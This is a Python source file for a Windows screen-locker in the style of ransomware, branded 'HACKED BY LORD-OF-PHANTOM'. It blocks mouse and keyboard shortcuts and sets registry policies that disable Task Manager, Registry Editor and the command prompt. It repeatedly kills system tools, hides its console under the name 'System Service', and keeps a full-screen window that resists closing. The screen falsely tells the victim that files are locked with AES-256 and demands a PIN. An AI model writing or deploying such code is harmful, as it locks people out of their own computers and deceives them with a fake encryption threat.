import sys
import os
import subprocess
import time
import datetime
import tkinter as tk
from tkinter import messagebox
import urllib.request
import io
import threading
import platform
import random

# Auto install required modules
def install_required_modules():
    required_modules = ['pillow', 'keyboard', 'pynput']
    for module in required_modules:
        try:
            if module == 'pillow': __import__('PIL')
            elif module == 'keyboard': __import__('keyboard')
            elif module == 'pynput': __import__('pynput')
        except ImportError:
            pip_module = 'Pillow' if module == 'pillow' else module
            try:
                if os.name == 'nt':
                    startupinfo = subprocess.STARTUPINFO()
                    startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
                    startupinfo.wShowWindow = 0
                    subprocess.check_call([sys.executable, '-m', 'pip', 'install', pip_module, '--quiet'], 
                                        startupinfo=startupinfo, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                else:
                    subprocess.check_call([sys.executable, '-m', 'pip', 'install', pip_module, '--quiet'], 
                                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except Exception as e:
                print(f"Error installing {module}: {e}")
                return False
    return True

if not install_required_modules():
    sys.exit(1)

from PIL import Image, ImageTk, ImageDraw
import keyboard
from pynput import mouse

# Conditional import for Windows registry
if os.name == 'nt':
    try:
        import winreg
    except ImportError:
        winreg = None

# --- Fungsi Pendukung ---
def load_image_from_url(url):
    try:
        headers = {'User-Agent': 'Mozilla/5.0'}
        req = urllib.request.Request(url, headers=headers)
        with urllib.request.urlopen(req, timeout=5) as response:
            return Image.open(io.BytesIO(response.read()))
    except Exception as e:
        print(f"Error loading image: {e}")
        return None

def try_multiple_image_sources():
    urls = ["https://raw.githubusercontent.com/memed123-del/kk/refs/heads/main/IMG_20251011_193035_940.jpg", "https://i.imgur.com/9E2z3w3.png"]
    for url in urls:
        img = load_image_from_url(url.strip())
        if img: return img
    return None

def create_default_image():
    img = Image.new('RGB', (200, 200), color='black')
    d = ImageDraw.Draw(img)
    d.rectangle([40, 40, 160, 160], fill='red', outline='white')
    d.text((50, 80), "LOCKED", fill='white')
    return img

def block_mouse():
    try:
        mouse_listener = mouse.Listener(
            on_move=lambda x, y: False,
            on_click=lambda x, y, button, pressed: False,
            on_scroll=lambda x, y, dx, dy: False
        )
        mouse_listener.daemon = True
        mouse_listener.start()
        return mouse_listener
    except Exception as e:
        print(f"Error blocking mouse: {e}")
        return None

def block_dangerous_combinations():
    """Hanya blokir kombinasi berbahaya, bukan tombol individual"""
    dangerous_combinations = [
        ('alt', 'f4'),
        ('ctrl', 'esc'),
        ('ctrl', 'shift', 'esc'),
        ('ctrl', 'alt', 'del'),
        ('alt', 'tab'),
        ('windows', 'd'),
        ('windows', 'm'),
        ('windows', 'r')
    ]
    
    for combo in dangerous_combinations:
        try:
            keyboard.add_hotkey('+'.join(combo), lambda: None, suppress=True)
        except:
            pass

def disable_system_functions(stop_flag):
    if os.name == 'nt' and winreg:
        # Disable Task Manager via registry
        try:
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path)
            winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(key)
        except Exception as e:
            print(f"Error disabling Task Manager: {e}")
        
        # Disable Registry Editor
        try:
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path)
            winreg.SetValueEx(key, "DisableRegistryTools", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(key)
        except Exception as e:
            print(f"Error disabling Registry Editor: {e}")
        
        # Disable Command Prompt
        try:
            key_path = r"Software\Policies\Microsoft\Windows\System"
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path)
            winreg.SetValueEx(key, "DisableCMD", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(key)
        except Exception as e:
            print(f"Error disabling Command Prompt: {e}")
    
    # Blokir kombinasi berbahaya saja
    block_dangerous_combinations()
    
    while not stop_flag():
        if os.name == 'nt':
            # Kill common system tools
            tools = ['taskmgr.exe', 'cmd.exe', 'powershell.exe', 'regedit.exe', 'msconfig.exe', 'control.exe']
            for tool in tools:
                try:
                    os.system(f'taskkill /f /im {tool} >nul 2>&1')
                except:
                    pass
                
        time.sleep(0.1)

def prevent_window_close(root):
    """Mencegah window ditutup dengan cara apapun"""
    # Override semua event close
    root.protocol("WM_DELETE_WINDOW", lambda: None)
    root.bind("<Destroy>", lambda e: prevent_window_destroy(root))
    root.bind("<Unmap>", lambda e: root.deiconify())
    root.bind("<FocusOut>", lambda e: root.focus_force())
    root.bind("<Map>", lambda e: root.attributes('-topmost', True))
    
    # Blokir kombinasi berbahaya
    dangerous_combinations = [
        "<Alt-F4>", "<Control-F4>", "<Escape>", "<Control-c>", 
        "<Control-w>", "<Control-q>", "<Control-x>", "<Alt-space>",
        "<Alt-Escape>", "<Control-Alt-Delete>", "<Print>", "<Scroll_Lock>",
        "<Pause>", "<F1>", "<F2>", "<F3>", "<F4>", "<F5>", "<F6>", "<F7>", 
        "<F8>", "<F9>", "<F10>", "<F11>", "<F12>"
    ]
    
    for combo in dangerous_combinations:
        root.bind(combo, lambda e: "break")

def prevent_window_destroy(root):
    """Mencegah window hancur"""
    try:
        if root.winfo_exists():
            root.deiconify()
            root.attributes('-topmost', True)
            root.focus_force()
            root.attributes('-fullscreen', True)
            root.overrideredirect(True)
    except:
        pass

# --- Class Utama dengan Logika Input yang Solid ---
class FullscreenHacked:
    def __init__(self):
        self.correct_pin = "1234"  # GANTI PIN DI SINI
        self.stop_blocker = False
        self.mouse_listener = None
        
        # Blokir mouse
        self.mouse_listener = block_mouse()
        
        # Setup window
        self.root = tk.Tk()
        self.root.attributes('-fullscreen', True)
        self.root.attributes('-topmost', True)
        self.root.config(bg='black', cursor='none')
        self.root.overrideredirect(True)
        
        # Cegah window ditutup
        prevent_window_close(self.root)
        
        # Setup UI
        self.setup_ui()
        
        # Mulai system blocker
        threading.Thread(target=disable_system_functions, args=(lambda: self.stop_blocker,), daemon=True).start()
        
        # Mulai protection loops
        threading.Thread(target=self.protection_loop, daemon=True).start()
        self.start_focus_management()

    def setup_ui(self):
        main_frame = tk.Frame(self.root, bg='black')
        main_frame.pack(expand=True, fill='both')
        
        content_frame = tk.Frame(main_frame, bg='black')
        content_frame.place(relx=0.5, rely=0.5, anchor='center')

        # Time
        self.time_label = tk.Label(main_frame, font=('Courier', 12), fg='white', bg='black')
        self.time_label.place(x=20, y=20)
        self.update_time()

        # Logo
        img = try_multiple_image_sources() or create_default_image()
        if img:
            img.thumbnail((150, 150))
            photo = ImageTk.PhotoImage(img)
            lbl = tk.Label(content_frame, image=photo, bg='black')
            lbl.image = photo
            lbl.pack(pady=10)

        # === TEKS HACKED BY LORD-OF-PHANTOM - WARNA PUTIH ===
        tk.Label(content_frame, text="HACKED BY LORD-OF-PHANTOM", font=('Courier', 18, 'bold'), fg='white', bg='black').pack(pady=5)
        
        # === TEKS JEPANG "LOCKED BY AES-256" - WARNA PUTIH ===
        tk.Label(content_frame, text="AES-256 でロックされました", font=('Courier', 16, 'bold'), fg='white', bg='black').pack(pady=5)
        
        tk.Label(content_frame, text="SYSTEM LOCKED", font=('Courier', 40, 'bold'), fg='red', bg='black').pack()
        tk.Label(content_frame, text="ENTER PIN TO DECRYPT FILES", font=('Courier', 14), fg='white', bg='black').pack(pady=10)

        # === INPUT PIN SECTION - LOGIKA SOLID DARI KODE KEDUA ===
        pin_frame = tk.Frame(content_frame, bg='black')
        pin_frame.pack(pady=20)
        
        tk.Label(pin_frame, text="ENTER PIN:", 
                font=('Courier', 14, 'bold'), fg='white', bg='black').pack(pady=5)
        
        # PIN ENTRY DENGAN BINTANG (*)
        self.pin_entry = tk.Entry(pin_frame, font=('Courier', 24), 
                                bg='#1a1a1a', fg='lime', 
                                justify='center', width=10,
                                show='*',  # INI YANG BUAT JADI BINTANG
                                insertbackground='lime',
                                bd=2, relief='solid')
        self.pin_entry.pack(pady=10, padx=20)
        self.pin_entry.focus_force()
        
        # BINDING ENTER YANG PASTI BEKERJA (Seperti kode kedua)
        self.pin_entry.bind('<Return>', lambda e: self.check_pin())  # Keyboard Enter
        self.pin_entry.bind('<KP_Enter>', lambda e: self.check_pin())  # Numpad Enter
        self.root.bind('<Return>', lambda e: self.check_pin())  # Global binding
        self.root.bind('<KP_Enter>', lambda e: self.check_pin())  # Global numpad
        
        # VALIDASI INPUT YANG BENAR (Seperti kode kedua)
        self.pin_entry.configure(validate="key", 
                               validatecommand=(self.root.register(self.validate_numeric), '%S'))
        
        # Tombol Unlock untuk konsistensi
        btn_unlock = tk.Button(content_frame, text="[ UNLOCK ]", command=self.check_pin, 
                              bg='black', fg='white', font=('Courier', 12), relief='flat', 
                              activebackground='red', activeforeground='white')
        btn_unlock.pack(pady=5)

        self.status_var = tk.StringVar(value="Enter PIN and press ENTER")
        tk.Label(content_frame, textvariable=self.status_var, 
                font=('Courier', 10), fg='gray', bg='black').pack(pady=10)

        tk.Label(main_frame, text="© 2025 Glitch-HAT Cyber Team", font=('Courier', 10), fg='gray', bg='black').place(relx=0.5, rely=0.95, anchor='center')

    def validate_numeric(self, char):
        """Hanya izinkan karakter numerik - Logika solid dari kode kedua"""
        return char.isdigit() or char == ""  # Izinkan empty string untuk backspace

    def check_pin(self):
        """Verifikasi PIN dengan logika yang solid"""
        pin = self.pin_entry.get().strip()
        
        if pin == self.correct_pin:
            self.status_var.set("✓ PIN CORRECT! RESTORING SYSTEM...")
            self.pin_entry.config(fg='green')
            self.root.update()
            time.sleep(1)
            self.on_closing()
        else:
            self.status_var.set("✗ INVALID PIN! ACCESS DENIED")
            self.root.bell()
            self.shake_window()
            self.pin_entry.delete(0, tk.END)
            self.root.after(1000, lambda: self.pin_entry.focus_force())

    def shake_window(self):
        """Efek guncang seperti kode kedua"""
        original_x = self.root.winfo_x()
        original_y = self.root.winfo_y()
        
        for _ in range(3):
            offset = 15
            self.root.geometry(f"+{original_x + offset}+{original_y + offset}")
            self.root.update()
            time.sleep(0.03)
            self.root.geometry(f"+{original_x - offset}+{original_y - offset}")
            self.root.update()
            time.sleep(0.03)
        
        self.root.geometry(f"+{original_x}+{original_y}")

    def update_time(self):
        self.time_label.config(text=datetime.datetime.now().strftime("%Y-%m-%d | %H:%M:%S"))
        self.root.after(1000, self.update_time)

    def start_focus_management(self):
        """Sistem focus management yang tidak mengganggu input (Seperti kode kedua)"""
        def force_focus():
            try:
                if self.root.winfo_exists():
                    self.root.attributes('-topmost', True)
                    self.root.focus_force()
                    self.root.lift()
                    
                    # Force focus ke PIN entry tapi hanya jika belum ada focus
                    current_focus = self.root.focus_get()
                    if current_focus != self.pin_entry and self.pin_entry.winfo_exists():
                        self.pin_entry.focus_force()
            except:
                pass
            finally:
                self.root.after(50, force_focus)  # Interval 50ms - cukup cepat tapi tidak mengganggu
        
        def prevent_minimize():
            try:
                if self.root.winfo_exists():
                    if self.root.state() == 'iconic':
                        self.root.deiconify()
                        self.root.attributes('-fullscreen', True)
                    if not self.root.attributes('-fullscreen'):
                        self.root.attributes('-fullscreen', True)
            except:
                pass
            finally:
                self.root.after(100, prevent_minimize)
        
        force_focus()
        prevent_minimize()

    def protection_loop(self):
        """Loop proteksi dasar"""
        while not self.stop_blocker:
            try:
                if self.root.winfo_exists():
                    self.root.attributes('-fullscreen', True)
                    self.root.attributes('-topmost', True)
            except:
                break
            time.sleep(0.1)

    def on_closing(self):
        self.stop_blocker = True
        
        # Restore input
        try:
            keyboard.unhook_all()
        except:
            pass
        
        try:
            if self.mouse_listener:
                self.mouse_listener.stop()
        except:
            pass
        
        # Restore system functions
        if os.name == 'nt' and winreg:
            try:
                # Restore registry settings
                keys_to_restore = [
                    (r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableTaskMgr"),
                    (r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableRegistryTools"),
                    (r"Software\Policies\Microsoft\Windows\System", "DisableCMD")
                ]
                
                for key_path, value_name in keys_to_restore:
                    try:
                        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE)
                        winreg.DeleteValue(key, value_name)
                        winreg.CloseKey(key)
                    except:
                        pass
            
                # Start explorer
                os.system('start explorer.exe >nul 2>&1')
            except:
                pass
                
        # Destroy window
        try:
            self.root.destroy()
        except:
            pass
        
        sys.exit(0)

    def run(self):
        try:
            # Hide console di Windows
            if os.name == 'nt':
                try:
                    import ctypes
                    ctypes.windll.kernel32.SetConsoleTitleW("System Service")
                    hwnd = ctypes.windll.kernel32.GetConsoleWindow()
                    if hwnd:
                        ctypes.windll.user32.ShowWindow(hwnd, 0)  # SW_HIDE
                except:
                    pass
            
            # Pastikan PIN field dapat focus saat start
            self.root.after(100, lambda: self.pin_entry.focus_force())
            self.root.mainloop()
        except Exception as e:
            print(f"Main loop error: {e}")
            time.sleep(1)
            os.execv(sys.executable, [sys.executable] + sys.argv)

if __name__ == "__main__":
    app = FullscreenHacked()
    app.run()